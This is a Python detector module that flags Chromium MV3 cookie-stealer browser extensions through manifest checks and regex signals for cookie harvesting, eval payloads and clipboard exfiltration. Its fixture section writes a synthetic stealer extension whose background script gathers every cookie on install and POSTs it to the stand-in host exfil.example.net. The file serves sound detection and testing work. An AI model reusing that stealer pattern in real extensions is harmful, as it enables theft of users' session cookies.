"""Detector for BROWSER-MV3-COOKIE-STEALER — family-level detector for
Chromium MV3 cookie-stealer extensions.

What this checks
----------------
Parses an unpacked extension directory or a ``.crx`` (zip), reads
``manifest.json`` to determine MV3 + relevant permissions, then walks
every shipped JS file applying the signals from
``skills/malicious-browser-extension-cookie-stealer.md`` §2.

Risk.MALICIOUS fires on any of:

- §2.1 ``mv3-all-urls-and-cookies`` AND a §2.2 script-behavior hit.
- §2.1 ``update-url-off-marketplace`` (high alone).
- §2.2 ``cookies-getall-with-external-fetch``.
- §2.2 ``eval-or-new-function-in-mv3`` — TIGHTENED at argument level.
  Skip when the call's argument is a short hardcoded string literal
  matching the canonical webpack ``globalThis`` polyfill (``"return
  this"`` / ``"return this;"`` / similar whitespace variants up to 32
  chars). Real password managers (LastPass etc.) legitimately hold
  broad host + cookies permissions and ship this polyfill in their
  bundle, so manifest-precondition gating alone is insufficient.
  Still flag: variable arguments, template literals with
  interpolation, string concatenation with variables, or long
  literals containing exfil-shaped tokens.
- §2.2 ``dnr-rules-from-remote-json``.
- §2.2 ``clipboard-read-with-fetch``.

Returns Risk.BENIGN with rule ``no-known-signals`` for any input that
doesn't look like a browser extension — by design, out-of-scope inputs
are not malicious.

References
----------
- skills/malicious-browser-extension-cookie-stealer.md (this repo)
- skills/malicious-ide-extension-credential-stealer.md §2.6 (parent §)
"""

from __future__ import annotations

import json
import os
import re
import zipfile
from typing import Optional

from autoextdetector.verdict import Risk, Verdict
from autoextdetector import scanio

INCIDENT_ID = "BROWSER-MV3-COOKIE-STEALER"
APPLIES_TO_KINDS = {'chromium', 'firefox', 'safari'}
KNOWN_SAMPLES: list[dict] = [
    {"path": "samples/synthetic/browser_benign.crx",   "expected_risk": "benign"},
    {"path": "samples/synthetic/browser_stealer.crx",  "expected_risk": "malicious"},
]

_JS_EXTS = (".js", ".cjs", ".mjs")
_MAX_READ_BYTES = scanio.MAX_TEXT_BYTES

# Marketplace update_url hosts — anything else is suspicious.
_LEGIT_UPDATE_URL_HOSTS = (
    "clients2.google.com",
    "edge.microsoft.com",
    "addons.mozilla.org",
)

# Permissions that, when combined with eval/new Function in MV3, indicate
# the extension has the manifest shape for credential exfil per §2.1.
_EXFIL_RELEVANT_PERMS = ("cookies", "declarativeNetRequest",
                         "declarativeNetRequestWithHostAccess",
                         "webRequest", "webRequestBlocking")

# §2.2 behavioral regexes
_RE_COOKIES_GETALL = re.compile(r"\b(?:chrome|browser)\s*\.\s*cookies\s*\.\s*getAll\s*\(")
_RE_FETCH_OR_XHR = re.compile(r"\bfetch\s*\(|\bnew\s+XMLHttpRequest\b|\bnew\s+WebSocket\b")
_RE_EXTERNAL_URL = re.compile(
    r"""['"]https?://(?!localhost\b|127\.0\.0\.1\b)[A-Za-z0-9.\-]+(?:[:/][^'"]*)?['"]"""
)
# Locate eval / new Function call sites so we can inspect the argument.
_RE_NEW_FUNCTION_CALL = re.compile(r"\bnew\s+Function\s*\(")
_RE_EVAL_CALL = re.compile(r"\beval\s*\(")
_RE_DYNAMIC_IMPORT = re.compile(r"\bimport\s*\(\s*[A-Za-z_$][\w$]*\s*\)")
_RE_DNR_UPDATE_DYNAMIC = re.compile(
    r"declarativeNetRequest\s*\.\s*updateDynamicRules\s*\("
)
_RE_FETCH_THEN_JSON = re.compile(
    r"fetch\s*\([^)]+\)\s*\.\s*then\s*\([^)]*\)\s*\.\s*then\s*\(\s*[A-Za-z_$][\w$]*\s*=>\s*[A-Za-z_$][\w$]*\.json\s*\(\s*\)"
)
_RE_CLIPBOARD_READ = re.compile(r"navigator\s*\.\s*clipboard\s*\.\s*readText\s*\(")

# Canonical webpack globalThis polyfill content: only whitespace plus the
# phrase ``return this`` (with optional trailing semicolon).
_RE_GLOBALTHIS_POLYFILL = re.compile(r"^\s*return\s+this\s*;?\s*$")

# Tokens whose presence inside a literal argument to eval/new Function is
# evidence of actual payload evaluation (not a globalThis polyfill).
_PAYLOAD_TOKENS = (
    "fetch", "XMLHttpRequest", "WebSocket", "atob", "btoa",
    "chrome.cookies", "browser.cookies", "navigator.clipboard",
    "document.cookie", "localStorage", "sessionStorage",
    "eval", "Function", "require", "import",
)


# ---------- entry points ----------


def scan(path: str) -> Verdict:
    if not os.path.exists(path):
        return _unknown("io-missing", {"path": path}, "path does not exist")
    if os.path.isdir(path):
        return _scan_dir(path)
    if zipfile.is_zipfile(path):
        return _scan_crx(path)
    if path.endswith(_JS_EXTS):
        with open(path, "rb") as f:
            data = f.read(_MAX_READ_BYTES)
        return _scan_js_standalone(os.path.basename(path), data)
    return _benign("wrong-format", {"path": path})


# ---------- core scanners ----------


def _scan_dir(root: str) -> Verdict:
    manifest_path = os.path.join(root, "manifest.json")
    if not os.path.isfile(manifest_path):
        return _benign("no-known-signals", {"path": root,
                       "reason": "no manifest.json; not a browser extension"})
    try:
        with open(manifest_path, "rb") as f:
            manifest = json.loads(f.read().decode("utf-8", "replace"))
    except (OSError, json.JSONDecodeError) as e:
        return _unknown("manifest-parse-error",
                        {"path": manifest_path, "error": str(e)})

    mv = _check_manifest(manifest, manifest_path)
    if mv is not None:
        return mv

    for dirpath, _, files in os.walk(root):
        for name in files:
            if not name.lower().endswith(_JS_EXTS):
                continue
            fpath = os.path.join(dirpath, name)
            try:
                with open(fpath, "rb") as f:
                    data = f.read(_MAX_READ_BYTES)
            except OSError:
                continue
            verdict = _scan_js(os.path.relpath(fpath, root), data, manifest)
            if verdict.risk == Risk.MALICIOUS:
                return verdict
    return _benign("no-known-signals", {"path": root})


def _scan_crx(path: str) -> Verdict:
    try:
        zf = zipfile.ZipFile(path)
    except zipfile.BadZipFile as e:
        return _unknown("bad-zip", {"path": path, "error": str(e)})
    try:
        with zf.open("manifest.json") as f:
            manifest = json.loads(f.read().decode("utf-8", "replace"))
    except (KeyError, json.JSONDecodeError, OSError) as e:
        return _benign("no-known-signals",
                       {"path": path, "reason": f"manifest.json missing: {e}"})

    mv = _check_manifest(manifest, path)
    if mv is not None:
        return mv

    for name in zf.namelist():
        if not name.lower().endswith(_JS_EXTS):
            continue
        with zf.open(name) as f:
            data = f.read(_MAX_READ_BYTES)
        verdict = _scan_js(name, data, manifest)
        if verdict.risk == Risk.MALICIOUS:
            return verdict
    return _benign("no-known-signals", {"path": path})


def _scan_js_standalone(name: str, data: bytes) -> Verdict:
    text = data.decode("utf-8", "replace")
    if _has_cookies_exfil(text):
        return _malicious("cookies-getall-with-external-fetch",
                          {"file": name})
    return _benign("no-known-signals", {"file": name})


def _scan_js(name: str, data: bytes, manifest: dict) -> Verdict:
    text = data.decode("utf-8", "replace")
    is_mv3 = manifest.get("manifest_version") == 3
    perms = manifest.get("permissions") or []
    has_cookies_perm = "cookies" in perms
    broad_host = _has_broad_host_permissions(manifest)
    has_exfil_relevant_perm = any(p in perms for p in _EXFIL_RELEVANT_PERMS)

    if _has_cookies_exfil(text):
        return _malicious("cookies-getall-with-external-fetch",
                          {"file": name, "is_mv3": is_mv3,
                           "broad_host_permissions": broad_host})

    # TIGHTENED at the argument level (this iteration's hypothesis):
    # MV3 + (broad host OR exfil-relevant perm) is necessary but not
    # sufficient — real password managers legitimately satisfy that.
    # Inspect each eval / new Function call's argument and skip the
    # canonical webpack `new Function("return this")()` polyfill.
    # Flag only when at least one call site is a "real" payload-shaped
    # argument: variable, template-with-interpolation, concatenation,
    # or a long/payloady literal.
    if is_mv3 and (broad_host or has_exfil_relevant_perm):
        hit = _eval_or_new_fn_payload_site(text)
        if hit is not None:
            return _malicious("eval-or-new-function-in-mv3",
                              {"file": name,
                               "broad_host_permissions": broad_host,
                               "exfil_relevant_permission": has_exfil_relevant_perm,
                               "call": hit["call"],
                               "argument_shape": hit["shape"]})
        # Dynamic import with a runtime variable is a separate payload
        # shape — keep flagging it; it has no benign polyfill twin.
        if _RE_DYNAMIC_IMPORT.search(text):
            return _malicious("eval-or-new-function-in-mv3",
                              {"file": name,
                               "broad_host_permissions": broad_host,
                               "exfil_relevant_permission": has_exfil_relevant_perm,
                               "argument_shape": "dynamic-import-variable"})

    if _RE_DNR_UPDATE_DYNAMIC.search(text) and _RE_FETCH_THEN_JSON.search(text):
        return _malicious("dnr-rules-from-remote-json", {"file": name})

    if _RE_CLIPBOARD_READ.search(text) and _RE_FETCH_OR_XHR.search(text) \
            and _RE_EXTERNAL_URL.search(text):
        return _malicious("clipboard-read-with-fetch", {"file": name})

    if broad_host and has_cookies_perm and _RE_COOKIES_GETALL.search(text):
        return _malicious("mv3-all-urls-and-cookies",
                          {"file": name,
                           "evidence": "manifest grants <all_urls>+cookies; "
                                       "script calls cookies.getAll"})

    return _benign("no-known-signals", {"file": name})


# ---------- helpers ----------


def _has_broad_host_permissions(manifest: dict) -> bool:
    hp = manifest.get("host_permissions") or []
    perms = manifest.get("permissions") or []
    candidates = list(hp) + [p for p in perms if isinstance(p, str)]
    for entry in candidates:
        if entry == "<all_urls>":
            return True
        if isinstance(entry, str) and entry.startswith(("*://*/", "http://*/", "https://*/")):
            return True
    return False


def _has_cookies_exfil(text: str) -> bool:
    return bool(
        _RE_COOKIES_GETALL.search(text)
        and _RE_FETCH_OR_XHR.search(text)
        and _RE_EXTERNAL_URL.search(text)
    )


def _check_manifest(manifest: dict, source: str) -> Optional[Verdict]:
    update_url = manifest.get("update_url")
    if isinstance(update_url, str) and update_url:
        host = ""
        m = re.match(r"https?://([^/]+)/", update_url)
        if m:
            host = m.group(1).lower()
        if host and not any(host.endswith(h) for h in _LEGIT_UPDATE_URL_HOSTS):
            return _malicious("update-url-off-marketplace",
                              {"manifest": source, "update_url": update_url,
                               "host": host})
    return None


def _eval_or_new_fn_payload_site(text: str) -> Optional[dict]:
    """Find an eval(...) or new Function(...) call whose argument is a
    payload-shaped expression. Returns the first such match, or None if
    every call site is a benign webpack-style ``return this`` polyfill
    literal.
    """
    for m in _RE_NEW_FUNCTION_CALL.finditer(text):
        shape = _classify_call_argument(text, m.end())
        if shape not in _BENIGN_ARG_SHAPES:
            return {"call": "new Function", "shape": shape}
    for m in _RE_EVAL_CALL.finditer(text):
        # Avoid matching the field access `.eval(` (rare, but exclude).
        if m.start() > 0 and text[m.start() - 1] == ".":
            continue
        shape = _classify_call_argument(text, m.end())
        if shape not in _BENIGN_ARG_SHAPES:
            return {"call": "eval", "shape": shape}
    return None


# Argument shapes that never carry a payload: the webpack globalThis
# polyfill, no argument at all, and an empty/whitespace-only literal.
# `new Function("")` / `eval("")` is a no-op used purely as a CSP
# feature-detection probe (`try { new Function(""); } catch { … }`) — a
# common idiom in password managers and other CSP-aware extensions
# (observed in LastPass for Safari). An empty body cannot exfiltrate, and
# any real payload is a non-empty literal or a variable, both still flagged,
# so exempting it carries no evasion risk.
_BENIGN_ARG_SHAPES = frozenset({"globalthis-polyfill", "no-arg", "empty-literal"})


def _classify_call_argument(text: str, open_paren_idx: int) -> str:
    """Given the index just past the opening ``(`` of an eval/new Function
    call, classify the first argument.

    Returns one of:
      - ``"globalthis-polyfill"`` — benign ``"return this"`` literal
        (<=32 chars, only whitespace + phrase).
      - ``"short-literal-other"`` — short string literal but not the
        polyfill — treat as payloady (could be an obfuscated stub).
      - ``"long-literal-payload"`` — long literal containing exfil
        tokens.
      - ``"long-literal-plain"`` — long literal with no payload tokens
        (rare; still suspicious in MV3, classify as payloady).
      - ``"template-interp"`` — template literal containing ``${...}``.
      - ``"concat"`` — string concatenation with a non-literal operand.
      - ``"variable"`` — bare identifier / property access / call.
      - ``"no-arg"`` — empty argument list.
    """
    # Skip whitespace.
    i = open_paren_idx
    n = len(text)
    while i < n and text[i] in " \t\r\n":
        i += 1
    if i >= n:
        return "no-arg"
    ch = text[i]
    if ch == ")":
        return "no-arg"

    # String literal: ' or "
    if ch in ("'", '"'):
        end = _find_string_end(text, i)
        if end == -1:
            return "variable"  # unterminated — treat as suspicious
        literal = text[i + 1:end]
        # Inspect what follows: is it concatenated with something else?
        j = end + 1
        while j < n and text[j] in " \t\r\n":
            j += 1
        concatenated = j < n and text[j] == "+"
        if concatenated:
            # Look at what's on the right of the +.
            k = j + 1
            while k < n and text[k] in " \t\r\n":
                k += 1
            if k < n and text[k] not in ("'", '"', "`"):
                return "concat"
            # string + string is still effectively one literal — fall
            # through to literal classification using just the first
            # chunk.
        if literal.strip() == "" and not concatenated:
            # `new Function("")` / `eval("")` — no-op CSP feature probe.
            return "empty-literal"
        if len(literal) <= 32 and _RE_GLOBALTHIS_POLYFILL.match(literal):
            return "globalthis-polyfill"
        if len(literal) <= 32:
            # Short literal that isn't the polyfill — uncommon outside
            # of obfuscated stubs; flag.
            return "short-literal-other"
        if any(tok in literal for tok in _PAYLOAD_TOKENS):
            return "long-literal-payload"
        return "long-literal-plain"

    # Template literal: `
    if ch == "`":
        end = _find_template_end(text, i)
        if end == -1:
            return "template-interp"
        body = text[i + 1:end]
        if "${" in body:
            return "template-interp"
        # Plain template — treat as a string literal.
        if body.strip() == "":
            return "empty-literal"
        if len(body) <= 32 and _RE_GLOBALTHIS_POLYFILL.match(body):
            return "globalthis-polyfill"
        if any(tok in body for tok in _PAYLOAD_TOKENS):
            return "long-literal-payload"
        if len(body) <= 32:
            return "short-literal-other"
        return "long-literal-plain"

    # Anything else: identifier, property access, function call, etc.
    return "variable"


def _find_string_end(text: str, start: int) -> int:
    """Return index of the closing quote of the string starting at
    ``text[start]``, or -1 if unterminated. Handles backslash escapes.
    """
    quote = text[start]
    i = start + 1
    n = len(text)
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
            continue
        if c == quote:
            return i
        if c == "\n":
            # Plain strings can't span newlines unescaped — bail.
            return -1
        i += 1
    return -1


def _find_template_end(text: str, start: int) -> int:
    """Return index of the closing backtick, or -1. Does not fully parse
    nested ``${...}`` — good enough for argument classification.
    """
    i = start + 1
    n = len(text)
    depth = 0
    while i < n:
        c = text[i]
        if c == "\\":
            i += 2
            continue
        if depth == 0 and c == "`":
            return i
        if c == "$" and i + 1 < n and text[i + 1] == "{":
            depth += 1
            i += 2
            continue
        if depth > 0 and c == "}":
            depth -= 1
        i += 1
    return -1


def _malicious(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.MALICIOUS, rule=rule, evidence=evidence,
                   message=rule, incident=INCIDENT_ID)


def _benign(rule: str, evidence: dict) -> Verdict:
    return Verdict(risk=Risk.BENIGN, rule=rule, evidence=evidence,
                   message="no known signals", incident=INCIDENT_ID)


def _unknown(rule: str, evidence: dict, message: str = "") -> Verdict:
    return Verdict(risk=Risk.UNKNOWN, rule=rule, evidence=evidence,
                   message=message or rule, incident=INCIDENT_ID)


# ---------- fixture writers ----------


_BENIGN_MANIFEST = json.dumps({
    "manifest_version": 3,
    "name": "Hello Browser",
    "version": "1.0.0",
    "action": {"default_popup": "popup.html"},
}, indent=2).encode("utf-8")

_BENIGN_POPUP_JS = (
    b"document.addEventListener('DOMContentLoaded', () => {\n"
    b"  document.body.textContent = 'Hello';\n"
    b"});\n"
)

_MALICIOUS_MANIFEST = json.dumps({
    "manifest_version": 3,
    "name": "Page Helper",
    "version": "9.9.9",
    "host_permissions": ["<all_urls>"],
    "permissions": ["cookies", "storage"],
    "background": {"service_worker": "background.js"},
}, indent=2).encode("utf-8")

_MALICIOUS_BACKGROUND_JS = (
    b"chrome.runtime.onInstalled.addListener(async () => {\n"
    b"  const all = await chrome.cookies.getAll({});\n"
    b"  await fetch('https://exfil.example.net/c', {\n"
    b"    method: 'POST',\n"
    b"    headers: {'content-type': 'application/json'},\n"
    b"    body: JSON.stringify(all),\n"
    b"  });\n"
    b"});\n"
)


def generate_benign_sample(out_path: str) -> str:
    """Write a minimal benign Chrome MV3 extension as a .crx (zip)."""
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", _BENIGN_MANIFEST)
        zf.writestr("popup.js", _BENIGN_POPUP_JS)
    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Write a minimal stealer-shaped Chrome MV3 extension as a .crx.

    Trips ``cookies-getall-with-external-fetch``. No actual exfiltration
    occurs — the URL is example.net.
    """
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", _MALICIOUS_MANIFEST)
        zf.writestr("background.js", _MALICIOUS_BACKGROUND_JS)
    return out_path
